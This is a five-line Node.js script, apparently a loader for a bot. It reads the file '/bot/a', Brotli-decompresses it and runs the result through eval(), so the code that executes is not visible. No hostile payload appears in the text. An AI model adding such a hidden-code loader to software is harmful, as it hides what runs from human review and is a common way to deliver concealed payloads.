r=require
f=r('fs')
z=r('zlib')
s=z.brotliDecompressSync(f.readFileSync('/bot/a')).toString('utf8')
eval(s)
